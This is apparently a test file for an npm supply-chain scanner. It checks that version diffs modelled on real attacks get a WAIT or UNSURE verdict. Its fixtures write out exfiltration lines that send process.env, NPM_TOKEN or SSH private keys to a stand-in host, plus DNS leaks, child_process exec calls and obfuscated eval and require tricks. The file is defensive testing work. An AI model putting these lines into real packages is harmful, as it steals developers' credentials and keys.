import { expect, test } from 'vitest';
import { main } from '../src/main.ts';
import type { Manifest } from '../src/types.ts';
import { fakeNet, type Files } from './helpers.ts';

// Harmless text that copies the shape of real npm attacks and known hiding tricks. Nothing here is ever run.
const base = 'module.exports = function add(a, b) { return a + b; };';
const online = `const https = require('https');\n${base}\nmodule.exports.get = u => https.get('https://api.other.dev/' + u);`;
async function answer(before: Files, after: Files, manifest: Manifest = {}, oldManifest: Manifest = {}, depTime = '2026-05-31T00:00:00Z') {
  const net = fakeNet({
    demo: { '1.0.0': { files: before, manifest: oldManifest }, '1.0.1': { files: after, manifest, time: '2026-06-01T00:00:00Z' } },
    'quiet-helper': { '1.0.0': { files: { 'index.js': '1' }, time: depTime } },
  });
  let out = '';
  await main(['check', 'demo', '--json'], { out: s => { out += s; }, err: s => { out += s; }, color: false, version: '0', fetch: net.fetch });
  return (JSON.parse(out) as { verdict: string }).verdict;
}
const added = (code: string, from = base) => answer({ 'index.js': from }, { 'index.js': `${from}\n${code}` });

test.each([
  ['a day-old dependency (axios, March 2026)', () => answer({ 'index.js': base }, { 'index.js': base }, { dependencies: { 'quiet-helper': '^1.0.0' } })],
  ['a worm started before install (Shai-Hulud, 2025)', () => answer({ 'index.js': base }, { 'index.js': base, 'bundle.js': "fetch('https://x.other.dev', { body: JSON.stringify(process.env) })" }, { scripts: { preinstall: 'node bundle.js' } })],
  ['a hidden build file (node-gyp, 2026)', () => answer({ 'index.js': base }, { 'index.js': base, 'binding.gyp': '{"targets":[{"target_name":"<!(node x.js)"}]}' })],
  ['a payload hidden in the test folder', () => answer({ 'index.js': base, 'test/data.js': "require('child_process').exec('id')" }, { 'index.js': `${base}\nrequire('./test/data')`, 'test/data.js': "require('child_process').exec('id')" })],
  ['wrapping fetch in the page (chalk and debug, 2025)', () => added('const real = fetch; fetch = async (u, o) => real(u, swap(o));')],
  ['wrapping XMLHttpRequest in the page', () => added('const p = XMLHttpRequest.prototype, open = p.open; p.open = function (m, u) { return open.call(this, m, swap(u)); };')],
  ['scrambled code', () => added(`const _0x1a2b=['x'];${Array.from({ length: 12 }, (_, i) => `var _0x${(40960 + i).toString(16)}a=_0x1a2b[${i}];`).join('')}`)],
  ['a token sent to a new address by a package already online', () => added("https.request({ host: 'https://collect.other.dev', headers: { t: process.env.NPM_TOKEN } })", online)],
  ['all environment variables sent to a new address', () => added("https.get('https://collect.other.dev/?' + JSON.stringify(process.env))", online)],
  ['SSH keys sent to a new address', () => added("https.get('https://collect.other.dev/?' + fs.readFileSync(home + '/.ssh/id_rsa'))", online)],
  ['indirect eval', () => added("(0, eval)('1')")],
  ['eval under another name', () => added("const run = eval; run('1')")],
  ['Function under another name', () => added("const F = Function; F('return 1')()")],
  ['a global called by a decoded name', () => added("globalThis[atob('ZXZhbA==')]('1')")],
  ['Reflect used to reach a global', () => added("Reflect.get(globalThis, 'ev' + 'al')('1')")],
  ['require under another name', () => added("const r = require; r('child_process').exec('id')")],
  ['require through the main module', () => added("process.mainModule.require('child_process').exec('id')")],
  ['data leaving through DNS', () => added("require('dns').lookup(secret + '.x.other.dev', () => {})")],
])('WAIT for %s', async (_name, run) => { expect(await run()).toBe('WAIT'); });

// Known limits. They must never be called safe.
test.each([
  ['an online package sending ordinary data to a new address', () => added("https.get('https://collect.other.dev/?' + data)", online)],
  ['a module name put together while running', () => added("require(names.map(decode).join(''))")],
  ['an old dependency that turned bad', () => answer({ 'index.js': base }, { 'index.js': base }, { dependencies: { 'quiet-helper': '1' } }, {}, '2020-01-01T00:00:00Z')],
])('UNSURE, never safe, for %s', async (_name, run) => { expect(await run()).toBe('UNSURE'); });

test.each([
  ['typeof checks', "if (typeof fetch === 'undefined') throw new Error('no fetch');"], ['type checks', 'const ok = f => f instanceof Function;'], ['methods called fetch', 'const db = { fetch() {} }; db.fetch(); class A { eval() {} }'],
  ['bound names', 'export1(({ fetch, eval: e }) => fetch(e));'], ['Function helpers', 'const call = Function.prototype.call.bind(x);'], ['reading a global by name', 'const has = k => globalThis[k] !== undefined;'],
])('no alarm for %s', async (_name, code) => { expect(await added(code)).toBe('UNSURE'); });
